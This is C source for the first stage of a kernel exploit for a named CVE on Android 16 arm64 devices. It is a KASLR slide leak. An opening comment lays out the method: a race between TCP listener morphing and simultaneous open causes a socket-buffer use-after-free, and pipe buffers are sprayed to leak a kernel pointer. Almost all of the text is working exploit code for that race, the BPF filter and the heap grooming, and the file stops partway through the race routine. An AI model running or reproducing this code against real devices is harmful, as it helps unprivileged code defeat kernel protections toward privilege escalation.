/*
 * CVE-2026-143204 — Android/arm64 port, stage A: KASLR slide leak.
 *
 * Target: 6.12.81-android16-6-g84df9a467c3b-abogki592481371-4k
 * (arm64 Android 16 GKI), shell uid 2000, SELinux Enforcing.
 *
 * Mechanics (public research by Hyunwoo Kim / @v4bel; own implementation):
 *   - an IPv6 TCP listener with TCP_DEFER_ACCEPT and a classic BPF filter
 *     delays one packet after its listener-state check;
 *   - the listener is morphed with connect(AF_UNSPEC) while a second
 *     connection (V/Q simultaneous open) queues out-of-order data;
 *   - when the delayed packet finally creates a request child, the child
 *     shallow-copies the parent's OOO RB tree, is discarded, and frees an
 *     sk_buff the parent still references;
 *   - an auxiliary TCP packet (B) is placed in that freed fclone slot and
 *     then freed through the stale tree; its data page goes back to the
 *     buddy allocator while the receive queue still references it;
 *   - kmalloc-2k pipe ring slabs (order-3, 8 pages) reuse the order-3 page
 *     fragment holding B; MSG_PEEK of B's 64 bytes exposes the third
 *     pipe_buffer's ops pointer (anon_pipe_buf_ops + KASLR slide).
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <inttypes.h>
#include <limits.h>
#include <linux/filter.h>
#include <linux/futex.h>
#include <linux/sock_diag.h>
#include <linux/tcp.h>
#include <netinet/in.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "profile.h"

#ifndef IPV6_2292PKTOPTIONS
#define IPV6_2292PKTOPTIONS 6
#endif
#ifndef IPV6_PKTINFO
#define IPV6_PKTINFO 50
#endif

#ifndef BPF_MAXINSNS
#define BPF_MAXINSNS 4096
#endif
#ifndef IPV6_MINHOPCOUNT
#define IPV6_MINHOPCOUNT 73
#endif
#ifndef IPV6_V6ONLY
#define IPV6_V6ONLY 26
#endif
#ifndef TCP_DEFER_ACCEPT
#define TCP_DEFER_ACCEPT 9
#endif
#ifndef PR_GET_SECUREBITS
#define PR_GET_SECUREBITS 27
#endif

/* Active kernel profile: loaded at startup from the flat-JSON profile
 * (profiles/<device>-<build>-cve143204-profile.json), so no kernel
 * address, struct offset or KASLR window is compiled in.  Symbol values
 * are link-time VAs; runtime VA = link + slide. */
static struct cve143204_profile g_prof;

/* arm64 early KASLR (for reference, all numbers come from the profile):
 * range = (VMALLOC_END - KIMAGE_VADDR) / 2 with KIMAGE_VADDR =
 * 0xffffffc080000000, VMALLOC_END = 0xfffffffebf800000 => range =
 * 0x1f1fc00000; offset = range/2 + (range*seed >> 64) => 2 MiB aligned
 * inside [slide_min, slide_max). */

#define HOT_INSNS              4082U
#define PAY_OFFSETS_INSNS      3900U
#define HOT_X_DIVS             95U
#define LOST_LEN               96U
#define OOO_LEN                64U
#define PIPE_FILL_LEN          8193U
#define PIPE_DEFAULT_CAP       65536
#define PIPE_LEAK_COUNT        384U
#define PIPE_LEAK_SIZE         131072
#define PIPE_RETIRE_SIZE       16384
#define LEAK_LOST_SIZE         80U
#define CRED_B_LEN             96U
#define CRED_L_LEN             64U
#define LEAK_MAX_STAGES        8U
#define GLOBAL_RUNTIME_SEC     1800U
#define CONNECT_TIMEOUT_MS     500U
#define BARRIER_TIMEOUT_MS     2000U
#define RETRANSMIT_TIMEOUT_MS  5000U
#define RETAIN_TIMEOUT_MS      65000
#define BASE_PORT              20000U
#define PORT_GAP               4096U
#define MAX_ROUNDS             32U
#define MAX_FDS                48U

static const unsigned int leak_delay_us[LEAK_MAX_STAGES] = {
    8U, 7U, 6U, 5U, 4U, 9U, 10U, 3U
};

static uint64_t g_deadline_ns;
static volatile sig_atomic_t g_interrupted;

/* ---------------------------------------------------------------- basic */

static inline uint64_t now_ns(void)
{
    struct timespec ts;

    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * UINT64_C(1000000000) + (uint64_t)ts.tv_nsec;
}

static inline uint64_t after_ms(unsigned int ms)
{
    return now_ns() + (uint64_t)ms * UINT64_C(1000000);
}

static inline bool stopping(void)
{
    return g_interrupted != 0 || now_ns() >= g_deadline_ns;
}

static inline void relax_cpu(void)
{
    __asm__ __volatile__("yield" ::: "memory");
}

static void on_signal(int sig)
{
    (void)sig;
    g_interrupted = 1;
}

static void install_signals(void)
{
    struct sigaction sa;

    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = on_signal;
    sigemptyset(&sa.sa_mask);
    sigaction(SIGINT, &sa, NULL);
    sigaction(SIGTERM, &sa, NULL);
    sigaction(SIGALRM, &sa, NULL);
}

static int pin_cpu(int cpu)
{
    cpu_set_t set;

    if (cpu < 0)
        return EINVAL;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    return sched_setaffinity(0, sizeof(set), &set) == 0 ? 0 : errno;
}

static void futex_wait_word(atomic_int *word, int expected)
{
    syscall(SYS_futex, (int *)word, FUTEX_WAIT_PRIVATE, expected, NULL, NULL,
            0);
}

static void futex_wake_word(atomic_int *word)
{
    syscall(SYS_futex, (int *)word, FUTEX_WAKE_PRIVATE, INT_MAX, NULL, NULL,
            0);
}

static bool wait_word(atomic_int *word, uint64_t deadline)
{
    while (atomic_load_explicit(word, memory_order_acquire) == 0) {
        if (stopping() || now_ns() >= deadline)
            return false;
        relax_cpu();
    }
    return true;
}

static void busy_wait_us(unsigned int us)
{
    uint64_t end = now_ns() + (uint64_t)us * UINT64_C(1000);

    if (end > g_deadline_ns)
        end = g_deadline_ns;
    while (!g_interrupted && now_ns() < end)
        relax_cpu();
}

static int set_int_opt(int fd, int level, int optname, int value)
{
    if (setsockopt(fd, level, optname, &value, sizeof(value)) != 0)
        return errno;
    return 0;
}

static struct sock_filter insn(uint16_t code, uint8_t jt, uint8_t jf,
                               uint32_t k)
{
    struct sock_filter f = { code, jt, jf, k };

    return f;
}

/* ---------------------------------------------------------- socket utils */

static int attach_filter(int fd, const struct sock_filter *prog)
{
    struct sock_fprog fp = {
        .len = BPF_MAXINSNS,
        .filter = (struct sock_filter *)(uintptr_t)prog,
    };

    return setsockopt(fd, SOL_SOCKET, SO_ATTACH_FILTER, &fp, sizeof(fp)) == 0
               ? 0
               : errno;
}

static int detach_filter(int fd)
{
    int zero = 0;

    return setsockopt(fd, SOL_SOCKET, SO_DETACH_FILTER, &zero,
                      sizeof(zero)) == 0
               ? 0
               : errno;
}

static int send_exact_once(int fd, const void *data, size_t len)
{
    ssize_t n;

    do {
        n = send(fd, data, len, MSG_DONTWAIT | MSG_NOSIGNAL);
    } while (n < 0 && errno == EINTR && !stopping());
    return n == (ssize_t)len ? 0 : (n < 0 ? errno : EIO);
}

static int connect_wait(int fd, const struct sockaddr *addr, socklen_t alen,
                        uint64_t deadline)
{
    unsigned int quick = 0;

    for (;;) {
        int rc = connect(fd, addr, alen);

        if (rc == 0 || (rc < 0 && errno == EISCONN))
            return 0;
        if (rc < 0 && errno != EINPROGRESS && errno != EALREADY &&
            errno != EINTR)
            return errno;
        if (g_interrupted || now_ns() >= deadline)
            return ETIMEDOUT;
        if (++quick >= 128U)
            break;
        relax_cpu();
    }
    for (;;) {
        struct pollfd pfd = { .fd = fd, .events = POLLOUT };
        uint64_t now = now_ns();
        int timeout, rc, soerr = 0;
        socklen_t slen = sizeof(soerr);

        if (g_interrupted || now >= deadline)
            return ETIMEDOUT;
        timeout = (int)((deadline - now + 999999) / 1000000);
        if (timeout < 1)
            timeout = 1;
        rc = poll(&pfd, 1, timeout);
        if (rc < 0) {
            if (errno == EINTR)
                continue;
            return errno;
        }
        if (rc == 0)
            return ETIMEDOUT;
        if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &soerr, &slen) != 0)
            return errno;
        return soerr;
    }
}

static int accept_wait(int listener, uint64_t deadline)
{
    unsigned int quick = 0;

    for (;;) {
        int fd = accept4(listener, NULL, NULL, SOCK_NONBLOCK | SOCK_CLOEXEC);

        if (fd >= 0)
            return fd;
        if (errno != EAGAIN && errno != EWOULDBLOCK && errno != EINTR)
            return -errno;
        if (g_interrupted || now_ns() >= deadline)
            return -ETIMEDOUT;
        if (++quick >= 128U)
            break;
        relax_cpu();
    }
    for (;;) {
        struct pollfd pfd = { .fd = listener, .events = POLLIN };
        uint64_t now = now_ns();
        int timeout, rc, fd;

        if (g_interrupted || now >= deadline)
            return -ETIMEDOUT;
        timeout = (int)((deadline - now + 999999) / 1000000);
        if (timeout < 1)
            timeout = 1;
        rc = poll(&pfd, 1, timeout);
        if (rc < 0) {
            if (errno == EINTR)
                continue;
            return -errno;
        }
        if (rc == 0)
            return -ETIMEDOUT;
        fd = accept4(listener, NULL, NULL, SOCK_NONBLOCK | SOCK_CLOEXEC);
        if (fd >= 0)
            return fd;
        if (errno != EAGAIN && errno != EWOULDBLOCK && errno != EINTR)
            return -errno;
    }
}

/* IPv4 listener for auxiliary pairs */
static int make_v4_listener(struct sockaddr_in *out)
{
    struct sockaddr_in addr;
    socklen_t len = sizeof(addr);
    int fd, one = 1;

    fd = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (fd < 0)
        return -errno;
    if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0 ||
        setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0)
        goto fail;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) != 0 ||
        listen(fd, 64) != 0)
        goto fail;
    if (getsockname(fd, (struct sockaddr *)out, &len) != 0)
        goto fail;
    return fd;
fail: {
        int e = errno;

        close(fd);
        return -e;
    }
}

struct tcp_pair {
    int tx;
    int rx;
};

/* Connected IPv4 pair, filter attached to the receive side */
static int make_aux_pair(const struct sock_filter *filter, struct tcp_pair *p)
{
    struct sockaddr_in addr;
    int listener, accepted, err;

    p->tx = -1;
    p->rx = -1;
    listener = make_v4_listener(&addr);
    if (listener < 0)
        return -listener;
    p->tx = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (p->tx < 0) {
        err = errno;
        goto fail;
    }
    err = set_int_opt(p->tx, IPPROTO_TCP, TCP_NODELAY, 1);
    if (err)
        goto fail;
    err = connect_wait(p->tx, (struct sockaddr *)&addr, sizeof(addr),
                       after_ms(CONNECT_TIMEOUT_MS));
    if (err)
        goto fail;
    accepted = accept_wait(listener, after_ms(CONNECT_TIMEOUT_MS));
    if (accepted < 0) {
        err = -accepted;
        goto fail;
    }
    p->rx = accepted;
    err = set_int_opt(p->rx, IPPROTO_TCP, TCP_NODELAY, 1);
    if (err)
        goto fail;
    err = attach_filter(p->rx, filter);
    if (err)
        goto fail;
    close(listener);
    return 0;

fail:
    if (p->rx >= 0)
        close(p->rx);
    if (p->tx >= 0)
        close(p->tx);
    close(listener);
    p->rx = -1;
    p->tx = -1;
    return err;
}

static int read_ooo_packets(int fd, unsigned int *packets)
{
    struct tcp_info info;
    socklen_t len = sizeof(info);

    memset(&info, 0, sizeof(info));
    if (getsockopt(fd, IPPROTO_TCP, TCP_INFO, &info, &len) != 0)
        return errno;
    *packets = info.tcpi_rcv_ooopack;
    return 0;
}

static int read_sock_mem(int fd, unsigned int *rmem, unsigned int *backlog)
{
    uint32_t info[SK_MEMINFO_VARS];
    socklen_t len = sizeof(info);

    memset(info, 0, sizeof(info));
    if (getsockopt(fd, SOL_SOCKET, SO_MEMINFO, info, &len) != 0)
        return errno;
    if (len < (SK_MEMINFO_BACKLOG + 1U) * sizeof(info[0]))
        return EPROTO;
    *rmem = info[SK_MEMINFO_RMEM_ALLOC];
    *backlog = info[SK_MEMINFO_BACKLOG];
    return 0;
}

static int wait_queued(int fd, int need, uint64_t deadline)
{
    for (;;) {
        int queued = 0;

        if (ioctl(fd, FIONREAD, &queued) != 0)
            return errno;
        if (queued >= need)
            return 0;
        if (g_interrupted || now_ns() >= deadline)
            return ETIMEDOUT;
        usleep(1000);
    }
}

static int consume_exact(int fd, size_t len)
{
    unsigned char buf[LOST_LEN];
    size_t done = 0;

    if (len > sizeof(buf))
        return EINVAL;
    while (done < len) {
        ssize_t n = recv(fd, buf + done, len - done, MSG_DONTWAIT);

        if (n > 0) {
            done += (size_t)n;
            continue;
        }
        if (n < 0 && errno == EINTR)
            continue;
        return n < 0 ? errno : ECONNRESET;
    }
    return 0;
}

static int wait_all_acked(int fd, uint64_t deadline, unsigned int *last)
{
    for (;;) {
        struct tcp_info info;
        socklen_t len = sizeof(info);

        memset(&info, 0, sizeof(info));
        if (getsockopt(fd, IPPROTO_TCP, TCP_INFO, &info, &len) != 0)
            return errno;
        *last = info.tcpi_unacked;
        if (info.tcpi_unacked == 0)
            return 0;
        if (g_interrupted || now_ns() >= deadline)
            return ETIMEDOUT;
        usleep(1000);
    }
}

static unsigned int budget_pipes(void)
{
    struct rlimit rl;
    uint64_t fds;

    if (getrlimit(RLIMIT_NOFILE, &rl) != 0)
        return 0;
    if (rl.rlim_cur < rl.rlim_max) {
        rl.rlim_cur = rl.rlim_max;
        if (setrlimit(RLIMIT_NOFILE, &rl) != 0)
            return 0;
    }
    fds = rl.rlim_cur == RLIM_INFINITY ? UINT64_C(1000000) : rl.rlim_cur;
    if (fds <= MAX_FDS)
        return 0;
    fds = (fds - MAX_FDS) / 2U;
    if (fds > 768U)
        fds = 768U;
    return (unsigned int)fds;
}

static unsigned int create_pipes(int (*pipes)[2], unsigned int want)
{
    unsigned int made = 0;

    while (made < want && !stopping()) {
        if (pipe2(pipes[made], O_CLOEXEC) != 0)
            break;
        made++;
    }
    return made;
}

static unsigned int fill_pipes(int (*pipes)[2], unsigned int made)
{
    static unsigned char buf[PIPE_FILL_LEN];
    unsigned int i, filled = 0;

    memset(buf, 'Q', sizeof(buf));
    for (i = 0; i < made && !stopping(); i++) {
        size_t off = 0;

        while (off < sizeof(buf)) {
            ssize_t n = write(pipes[i][1], buf + off, sizeof(buf) - off);

            if (n > 0) {
                off += (size_t)n;
                continue;
            }
            if (n < 0 && errno == EINTR && !stopping())
                continue;
            break;
        }
        if (off != sizeof(buf))
            break;
        filled++;
    }
    return filled;
}

static void retire_pipes(int (*pipes)[2], unsigned int made)
{
    unsigned int i;

    for (i = 0; i < made; i++) {
        if (pipes[i][1] >= 0) {
            do {
                errno = 0;
            } while (fcntl(pipes[i][1], F_SETPIPE_SZ, PIPE_RETIRE_SIZE) <
                         0 && errno == EINTR);
        }
    }
}

static void close_pipes(int (*pipes)[2], unsigned int made)
{
    unsigned int i;

    for (i = 0; i < made; i++) {
        if (pipes[i][0] >= 0) {
            close(pipes[i][0]);
            pipes[i][0] = -1;
        }
        if (pipes[i][1] >= 0) {
            close(pipes[i][1]);
            pipes[i][1] = -1;
        }
    }
}

/* ------------------------------------------------------------ hot filter */

static struct sock_filter *build_hot_filter(unsigned int x_divs)
{
    struct sock_filter *p = calloc(BPF_MAXINSNS, sizeof(*p));
    size_t i = 0, jump_over_hot, classifier;
    unsigned int remaining, k;

    if (!p)
        return NULL;
    /* X = TCP payload offset (data offset field >> 4 << 2) */
    p[i++] = insn(BPF_LD | BPF_B | BPF_ABS, 0, 0, 12);
    p[i++] = insn(BPF_ALU | BPF_RSH | BPF_K, 0, 0, 4);
    p[i++] = insn(BPF_ALU | BPF_LSH | BPF_K, 0, 0, 2);
    p[i++] = insn(BPF_MISC | BPF_TAX, 0, 0, 0);
    p[i++] = insn(BPF_LD | BPF_W | BPF_LEN, 0, 0, 0);
    p[i++] = insn(BPF_JMP | BPF_JGT | BPF_X, 1, 0, 0);
    p[i++] = insn(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
    p[i++] = insn(BPF_LD | BPF_B | BPF_IND, 0, 0, 0);
    p[i++] = insn(BPF_JMP | BPF_JEQ | BPF_K, 1, 0, (uint32_t)'P');
    jump_over_hot = i++;
    remaining = HOT_INSNS - 1U;
    for (k = 0; k < PAY_OFFSETS_INSNS; k++)
        p[i++] = insn(BPF_LD | BPF_W | BPF_ABS, 0, 0,
                      SKF_AD_OFF + SKF_AD_PAY_OFFSET);
    remaining -= PAY_OFFSETS_INSNS;
    p[i++] = insn(BPF_LD | BPF_B | BPF_IND, 0, 0, 0);
    remaining--;
    if (x_divs != 0U) {
        p[i++] = insn(BPF_LDX | BPF_IMM, 0, 0, 1);
        remaining--;
        for (k = 0; k < x_divs; k++)
            p[i++] = insn(BPF_ALU | BPF_DIV | BPF_X, 0, 0, 0);
        remaining -= x_divs;
    }
    for (k = 0; k < remaining; k++)
        p[i++] = insn(BPF_ALU | BPF_MOD | BPF_K, 0, 0, UINT32_MAX);
    p[i++] = insn(BPF_ALU | BPF_LSH | BPF_K, 0, 0, 16);
    p[i++] = insn(BPF_RET | BPF_A, 0, 0, 0);

    classifier = i;
    if (classifier <= jump_over_hot + 1U ||
        classifier - jump_over_hot - 1U > UINT32_MAX) {
        free(p);
        return NULL;
    }
    p[jump_over_hot] =
        insn(BPF_JMP | BPF_JA, 0, 0,
             (uint32_t)(classifier - jump_over_hot - 1U));
    /* payload[0] == 'L' -> drop (0); everything else passes */
    p[i++] = insn(BPF_JMP | BPF_JEQ | BPF_K, 0, 1, (uint32_t)'L');
    p[i++] = insn(BPF_RET | BPF_K, 0, 0, 0);
    p[i++] = insn(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
    if (i != BPF_MAXINSNS) {
        free(p);
        return NULL;
    }
    return p;
}

/* -------------------------------------------------------------- the race */

struct old_arg {
    uint16_t port;
    int cpu;
    int fd;
    atomic_int ready, go, cancel, armed, done;
    atomic_int error;
};

struct lane {
    int fd;
    int cpu;
    bool sender;
    struct sockaddr_in6 dest;
    struct old_arg *old;
    atomic_int ready, go, cancel, done;
    uint64_t start_ns, deadline_ns;
    int final_error;
    int first_connect_errno;
    bool l_done, v_done, l_before_v;
    bool peer_inflight_sampled, peer_inflight_at_v;
};

struct held_round {
    int victim_fd, q_fd, old_fd;
};

struct race_result {
    int victim_fd, q_fd, old_fd;
    bool hazardous;
    unsigned int attempt;
    unsigned int victim_ooo;
    struct held_round held[MAX_ROUNDS];
    unsigned int held_count;
};

struct race_cfg {
    unsigned int attempts;
    unsigned int delay_us;
    uint64_t lead_ns, q_lag_ns, v_lag_ns;
    uint16_t port_offset;
};

static int make_victim(const struct sock_filter *filter, uint16_t port,
                       struct sockaddr_in6 *out)
{
    struct sockaddr_in6 addr;
    socklen_t len = sizeof(addr);
    int fd, one = 1, zero = 0, tmo = RETAIN_TIMEOUT_MS;

    fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (fd < 0)
        return -errno;
    if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0 ||
        setsockopt(fd, IPPROTO_IPV6, IPV6_V6ONLY, &zero, sizeof(zero)) != 0 ||
        setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0 ||
        setsockopt(fd, IPPROTO_TCP, TCP_DEFER_ACCEPT, &one, sizeof(one)) !=
            0 ||
        setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &tmo, sizeof(tmo)) !=
            0)
        goto fail;
    memset(&addr, 0, sizeof(addr));
    addr.sin6_family = AF_INET6;
    addr.sin6_port = htons(port);
    addr.sin6_addr = in6addr_any;
    if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) != 0 ||
        listen(fd, 16) != 0)
        goto fail;
    if (attach_filter(fd, filter) != 0)
        goto fail;
    if (getsockname(fd, (struct sockaddr *)out, &len) != 0)
        goto fail;
    out->sin6_addr = in6addr_loopback;
    return fd;
fail: {
        int e = errno;

        close(fd);
        return -e;
    }
}

static int make_q(uint16_t port, struct sockaddr_in6 *out)
{
    socklen_t len = sizeof(*out);
    int fd, one = 1, tmo = RETAIN_TIMEOUT_MS;

    fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (fd < 0)
        return -errno;
    if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0 ||
        setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0 ||
        setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &tmo, sizeof(tmo)) !=
            0)
        goto fail;
    memset(out, 0, sizeof(*out));
    out->sin6_family = AF_INET6;
    out->sin6_port = htons(port);
    out->sin6_addr = in6addr_loopback;
    if (bind(fd, (struct sockaddr *)out, sizeof(*out)) != 0 ||
        getsockname(fd, (struct sockaddr *)out, &len) != 0)
        goto fail;
    return fd;
fail: {
        int e = errno;

        close(fd);
        return -e;
    }
}

static void *old_thread(void *opaque)
{
    struct old_arg *a = opaque;
    struct sockaddr_in6 addr;
    int err;

    err = pin_cpu(a->cpu);
    if (err)
        goto fail;
    memset(&addr, 0, sizeof(addr));
    addr.sin6_family = AF_INET6;
    addr.sin6_addr = in6addr_loopback;
    addr.sin6_port = htons(a->port);
    a->fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (a->fd < 0) {
        err = errno;
        goto fail;
    }
    err = set_int_opt(a->fd, IPPROTO_TCP, TCP_NODELAY, 1);
    if (err)
        goto fail;
    err = connect_wait(a->fd, (struct sockaddr *)&addr, sizeof(addr),
                       after_ms(CONNECT_TIMEOUT_MS));
    if (err)
        goto fail;
    atomic_store_explicit(&a->ready, 1, memory_order_release);
    while (atomic_load_explicit(&a->go, memory_order_acquire) == 0) {
        if (atomic_load_explicit(&a->cancel, memory_order_relaxed) != 0 ||
            stopping()) {
            err = ECANCELED;
            goto fail;
        }
        relax_cpu();
    }
    if (atomic_load_explicit(&a->cancel, memory_order_acquire) != 0) {
        err = ECANCELED;
        goto fail;
    }
    atomic_store_explicit(&a->armed, 1, memory_order_release);
    err = send_exact_once(a->fd, "P", 1);
    if (err)
        atomic_store_explicit(&a->error, err, memory_order_release);
    atomic_store_explicit(&a->done, 1, memory_order_release);
    return NULL;

fail:
    atomic_store_explicit(&a->error, err ? err : EIO, memory_order_release);
    atomic_store_explicit(&a->ready, 1, memory_order_release);
    atomic_store_explicit(&a->armed, 1, memory_order_release);
    atomic_store_explicit(&a->done, 1, memory_order_release);
    return NULL;
}

static void lane_sample_v(struct lane *l, ssize_t sent, bool early)
{
    (void)early;
    if (sent != (ssize_t)OOO_LEN)
        return;
    l->v_done = true;
    l->l_before_v = l->l_done;
    l->peer_inflight_at_v =
        atomic_load_explicit(&l->old->done, memory_order_acquire) == 0;
    l->peer_inflight_sampled = true;
}

static int lane_connect_finish(int fd, const struct sockaddr *addr,
                               socklen_t alen, uint64_t deadline)
{
    unsigned int quick = 0;

    for (;;) {
        int rc = connect(fd, addr, alen);

        if (rc == 0 || (rc < 0 && errno == EISCONN))
            return 0;
        if (rc < 0 && errno != EINPROGRESS && errno != EALREADY &&
            errno != EINTR)
            return errno;
        if (g_interrupted || now_ns() >= deadline)
            return ETIMEDOUT;
        if (++quick >= 128U)
            break;
        relax_cpu();
    }
    for (;;) {
        struct pollfd pfd = { .fd = fd, .events = POLLOUT };
        uint64_t now = now_ns();
        int timeout, rc, soerr = 0;
        socklen_t slen = sizeof(soerr);

        if (g_interrupted || now >= deadline)
            return ETIMEDOUT;
        timeout = (int)((deadline - now + 999999) / 1000000);
        if (timeout < 1)
            timeout = 1;
        rc = poll(&pfd, 1, timeout);
        if (rc < 0) {
            if (errno == EINTR)
                continue;
            return errno;
        }
        if (rc == 0)
            return ETIMEDOUT;
        if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &soerr, &slen) != 0)
            return errno;
        return soerr;
    }
}

static void *lane_thread(void *opaque)
{
    struct lane *l = opaque;
    unsigned char lost[LOST_LEN];
    unsigned char vdata[OOO_LEN];
    int rc;

    l->final_error = pin_cpu(l->cpu);
    if (l->final_error)
        goto out;
    memset(lost, 'L', sizeof(lost));
    memset(vdata, 'V', sizeof(vdata));
    atomic_store_explicit(&l->ready, 1, memory_order_release);
    while (atomic_load_explicit(&l->go, memory_order_acquire) == 0) {
        if (atomic_load_explicit(&l->cancel, memory_order_relaxed) != 0 ||
            stopping()) {
            l->final_error = ECANCELED;
            goto out;
        }
        relax_cpu();
    }
    if (atomic_load_explicit(&l->cancel, memory_order_acquire) != 0) {
        l->final_error = ECANCELED;
        goto out;
    }
    while (!stopping() && now_ns() < l->start_ns)
        relax_cpu();
    rc = connect(l->fd, (const struct sockaddr *)&l->dest,
                 sizeof(l->dest));
    l->first_connect_errno = rc == 0 ? 0 : errno;
    if (rc != 0 && errno != EINPROGRESS && errno != EALREADY &&
        errno != EINTR && errno != EISCONN) {
        l->final_error = errno;
        goto out;
    }
    if (l->sender) {
        ssize_t n = send(l->fd, lost, sizeof(lost),
                         MSG_DONTWAIT | MSG_NOSIGNAL);

        l->l_done = n == (ssize_t)sizeof(lost);
        lane_sample_v(l,
                      send(l->fd, vdata, sizeof(vdata),
                           MSG_DONTWAIT | MSG_NOSIGNAL),
                      true);
    }
    l->final_error = lane_connect_finish(
        l->fd, (const struct sockaddr *)&l->dest, sizeof(l->dest),
        l->deadline_ns);
    if (l->final_error)
        goto out;
    if (l->sender && !l->l_done) {
        ssize_t n = send(l->fd, lost, sizeof(lost),
                         MSG_DONTWAIT | MSG_NOSIGNAL);

        l->l_done = n == (ssize_t)sizeof(lost);
    }
    if (l->sender && l->l_done && !l->v_done)
        lane_sample_v(l,
                      send(l->fd, vdata, sizeof(vdata),
                           MSG_DONTWAIT | MSG_NOSIGNAL),
                      false);
    if (l->sender && (!l->l_done || !l->v_done))
        l->final_error = errno ? errno : EIO;
out:
    atomic_store_explicit(&l->ready, 1, memory_order_release);
    atomic_store_explicit(&l->done, 1, memory_order_release);
    return NULL;
}

static int run_race(const struct race_cfg *cfg, const struct sock_filter *filter,
                    int old_cpu, int morph_cpu, int v_cpu, int q_cpu,
                    struct race_result *res)
{
    unsigned int attempt;

    memset(res, 0, sizeof(*res));
    res->victim_fd = -1;
    res->q_fd = -1;
    res->old_fd = -1;
    for (attempt = 1; attempt <= cfg->attempts && !stopping(); attempt++) {
        struct sockaddr_in6 vaddr, qaddr;
        struct sockaddr unspec;
        struct old_arg old;
        struct lane vl, ql;
        pthread_t old_tid, v_tid, q_tid;
        uint64_t start, deadline;
        unsigned int ooo = 0, ooo_after = 0;
        unsigned int rmem = UINT_MAX, backlog = UINT_MAX;
        int victim_fd = -1, q_fd = -1;
        int err = 0, post_err = 0, mem_err = 0;
        int t_err;
        bool old_started = false, v_started = false, q_started = false;
        bool v_joined = false, q_joined = false, old_joined = false;
        bool morphed = false, lanes_done = false;
        bool candidate_gate, usable_gate, root_gate, connected;
        uint16_t vport = (uint16_t)(BASE_PORT + cfg->port_offset +
                                    attempt - 1U);
        uint16_t qport = (uint16_t)(BASE_PORT + PORT_GAP +
                                    cfg->port_offset + attempt - 1U);

        memset(&unspec, 0, sizeof(unspec));
        unspec.sa_family = AF_UNSPEC;
        if (pin_cpu(morph_cpu) != 0)
            return EINVAL;
        victim_fd = make_victim(filter, vport, &vaddr);
        if (victim_fd < 0) {
            err = -victim_fd;
            victim_fd = -1;
            goto round_done;
        }
        q_fd = make_q(qport, &qaddr);
        if (q_fd < 0) {
            err = -q_fd;
            q_fd = -1;
            goto round_done;
        }
        memset(&old, 0, sizeof(old));
        old.port = ntohs(vaddr.sin6_port);
        old.cpu = old_cpu;
        old.fd = -1;
        atomic_init(&old.ready, 0);
        atomic_init(&old.go, 0);
        atomic_init(&old.cancel, 0);
        atomic_init(&old.armed, 0);
        atomic_init(&old.done, 0);
        atomic_init(&old.error, 0);
        memset(&vl, 0, sizeof(vl));
        memset(&ql, 0, sizeof(ql));
        atomic_init(&vl.ready, 0);
        atomic_init(&vl.go, 0);
        atomic_init(&vl.cancel, 0);
        atomic_init(&vl.done, 0);
        atomic_init(&ql.ready, 0);
        atomic_init(&ql.go, 0);
        atomic_init(&ql.cancel, 0);
        atomic_init(&ql.done, 0);
        vl.fd = victim_fd;
        vl.cpu = v_cpu;
        vl.sender = false;
        vl.dest = qaddr;
        vl.old = &old;
        ql.fd = q_fd;
        ql.cpu = q_cpu;
        ql.sender = true;
        ql.dest = vaddr;
        ql.old = &old;

        t_err = pthread_create(&v_tid, NULL, lane_thread, &vl);
        if (t_err) {
            err = t_err;
            goto round_done;
        }
        v_started = true;
        t_err = pthread_create(&q_tid, NULL, lane_thread, &ql);
        if (t_err) {
            err = t_err;
            goto round_done;
        }
        q_started = true;
        {
            uint64_t dl = after_ms(BARRIER_TIMEOUT_MS);

            while (!(atomic_load_explicit(&vl.ready, memory_order_acquire) &&
                     atomic_load_explicit(&ql.ready, memory_order_acquire))) {
                if (g_interrupted || now_ns() >= dl) {
                    err = ETIMEDOUT;
                    goto round_done;
                }
                relax_cpu();
            }
        }
        t_err = pthread_create(&old_tid, NULL, old_thread, &old);
        if (t_err) {
            err = t_err;
            goto round_done;
        }
        old_started = true;
        if (!wait_word(&old.ready, after_ms(BARRIER_TIMEOUT_MS)) ||
            atomic_load_explicit(&old.error, memory_order_acquire) != 0) {
            err = atomic_load_explicit(&old.error, memory_order_acquire);
            if (!err)
                err = ETIMEDOUT;
            goto round_done;
        }
        atomic_store_explicit(&old.go, 1, memory_order_release);
